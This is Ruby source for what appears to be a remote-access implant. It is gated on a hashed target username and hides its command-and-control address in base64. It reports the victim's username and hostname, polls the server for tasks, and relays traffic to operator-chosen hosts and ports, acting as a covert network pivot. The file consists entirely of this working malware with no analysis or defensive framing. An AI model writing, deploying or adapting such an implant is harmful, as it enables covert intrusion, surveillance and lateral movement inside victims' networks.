require 'digest'
require 'base64'
require 'uri'
require 'net/http'
def envkey()
  user = 'target_user'
  md5 = Digest::MD5.new
  md5.update user
  if md5.hexdigest == '61939095303cdd97c2a71db196a78a21'
    return Base64.decode64("aHR0cDovL2xvY2FsaG9zdDo4MDgw")
  else
    exit
  end
end
class Crypto
  def enc(data)
    Base64.encode64(data)
  end
  def dec(data)
    Base64.decode64(data)
  end
end
class Channel
  require 'socket'
  def initialize()
    @server = envkey()
    @crypto = Crypto.new
    imp_id = 'proxy1'
    user = ENV["USER"]
    comp = Socket.gethostname
    dom = Socket.gethostname
    rand = (0...5).map{(97+ rand(26)).chr}.join
    @rat_id = Base64.encode64("#{rand}:#{imp_id}:#{user}:#{comp}:#{dom}")
  end
  def get_task()
    get_task = URI("#{@server}/?id=#{@rat_id}")
    enc_task = Net::HTTP.get_response(get_task)
    @crypto.dec(enc_task.body)
  end
  def task_io(data)
    enc_output = @crypto.enc(data)
    post_output = URI("#{@server}/")
    post_response = Net::HTTP.post(post_output, enc_output)
    post_response.body
  end
end

require 'socket'
@interval = 5
@channel = Channel.new()
while true
  task = @channel.get_task()
  if (task != '') then
    puts task
    task_id = task.split(':')[0]
    host = task.split(':')[1]
    port = task.split(':')[2]
    output = nil
    loop do
      command = @channel.task_io("#{task_id}:get_command")
      if command == "close" then
        break
      elsif command == "connect" then
        s = TCPSocket.new host, port
        loop do
          if output != nil then
            chunk = @channel.task_io("#{task_id}:#{Base64.encode64(output)}")
            output = nil
          else
            chunk = @channel.task_io("#{task_id}:#{Base64.encode64('')}")
          end
          if chunk.length != 0 then
            input = Base64.decode64(chunk)
            if input.to_s == 'close' then
              puts "closing"
              break
            end
            s.send(input, 0)
          else
            output = s.recv_nonblock(0xFFFF) rescue nil
          end
        end
      end
      sleep @interval
    end
  end
  sleep @interval
end
